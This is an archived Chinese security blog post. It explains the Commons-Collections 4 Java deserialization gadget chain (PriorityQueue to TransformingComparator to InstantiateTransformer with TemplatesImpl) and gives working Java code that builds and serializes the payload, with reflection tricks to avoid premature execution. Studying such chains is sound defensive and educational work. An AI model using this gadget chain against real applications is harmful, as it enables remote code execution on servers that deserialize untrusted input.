---
title: commons-collections 4
author: fault
blog_name: fault's blog - 风起青萍末，云梦烟水间
blog_url: https://fault.thisis.host/
source_url: https://fault.thisis.host/2024/03/21/commons-collections%204
published_at: '2024-03-21'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- 总结 1
- 年终总结 1
- 比赛wp 4
- 渗透测试 4
- Web 2
- Java各种注入 1
- Java 10
- 春秋云境 3
- IOT 1
- 域相关 4
- 日常 1
- Crypto 2
summary: 呜呜呜maven构建的好快，我猫猫都没看完 CC4了喵，加油喵 直接看yso的吧 PriorityQueue.readObjet->TransformingComparator.compare->CC3.InstantiateTransformer
  之后 TransformingComp
license: 版权归原作者所有
content_hash: sha256:66c9c58f1fd14ffc7d418edee1446aa6330e8eef6d071585f504d64c91d165e3
---

> **原文标题**：commons-collections 4
> **作者 / 博客**：fault（[fault's blog - 风起青萍末，云梦烟水间](https://fault.thisis.host/)）
> **原文链接**：<https://fault.thisis.host/2024/03/21/commons-collections%204>
> **发布日期**：2024-03-21 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

呜呜呜maven构建的好快，我猫猫都没看完

CC4了喵，加油喵
直接看yso的吧
PriorityQueue.readObjet->TransformingComparator.compare->CC3.InstantiateTransformer 之后

## TransformingComparator

我们先分析一下cc3和cc4中不同之处的关键
点，就是这个compare方法，二者有什么不一样
CC3中

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206184529.png)

CC4中

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206184512.png)

二者所实现的接口不同，CC4实现了Serializable接口而CC3中没有

所以我们开始写代码咯

```java
        TemplatesImpl templates =  new TemplatesImpl();
        Class templatesClazz = templates.getClass();

        Field nameField = templatesClazz.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaaa");

        Field bytecodeField = templatesClazz.getDeclaredField("_bytecodes");
        bytecodeField.setAccessible(true);
        byte[] code = Files.readAllBytes(Paths.get("D:\\codefile\\java\\out\\Test.class"));
        byte[][] codes = {code};
        bytecodeField.set(templates,codes);

//       InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates});
       Transformer[] transformers = new Transformer[]{
               new ConstantTransformer(TrAXFilter.class),
               new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates})
       };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
```

前面一样的就直接贴过来了，不再说原理了，拿这里举例子，如果我们现在就想让它代码执行，只需要调用ChainedTransform的transform方法，那么我们开始继续向上

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206185124.png)

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206185145.png)

现在就应该很清楚怎么做了
我们接下来的逻辑应该是这样

```java
TransformingComparator transformingComparator = new TransformingComparator(chainedTransformer);

PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);
```

我们进行序列化和反序列化，发现并没有弹出计算器，所以我们看看缺了什么

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206190635.png)

我们发现它进入heapify方法后没有进这个siftdown，所以我们的size是有问题的
我们看看有什么方法可以增加size，很简单，里面有一个add函数，我们调用它就可以增加长度
但是当我们add之后发现报错了
我们跟进去发现它也调用了compare方法

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206191049.png)

那它就直接会走错路，类似之前的情况，直接执行，没有走反序列化这条路
那怎么办，我们就像上次C6的时候，先给它赋值为不能直接执行的一个类，然后在走完add之后在给它加进去，就像这样

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206191411.png)

我们这里的代码如下

```java
Class transformingComparatorclazz = transformingComparator.getClass();
Field transformerField = transformingComparatorclazz.getDeclaredField("transformer");
transformerField.setAccessible(true);
transformerField.set(transformingComparator,chainedTransformer);

serialize(priorityQueue);
unserialize("ser.bin");
```

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240206191930.png)

成功！
